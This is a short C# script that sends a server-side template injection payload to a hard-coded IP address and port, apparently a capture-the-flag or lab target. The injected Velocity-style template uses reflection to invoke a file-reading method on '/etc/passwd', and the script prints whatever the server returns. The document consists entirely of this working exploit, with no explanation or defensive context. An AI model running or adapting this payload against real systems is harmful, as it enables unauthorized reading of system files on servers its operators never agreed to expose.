using System.Net.Http;

var c = new HttpClient();

var text = @"
    #set($class = $name.getClass().forName('Main'))
    #set($method = $class.getDeclaredMethod('readFileToString', $name.class, $name.class))
    #set($result = $method.invoke($null, '/etc/passwd', ''))
    $result
";

var content = new FormUrlEncodedContent(new[]
{
    new KeyValuePair<string, string>("text", text)
});

var response = await c.PostAsync("http://154.57.164.72:30982/", content);

var responseString = await response.Content.ReadAsStringAsync();

Console.WriteLine(responseString);
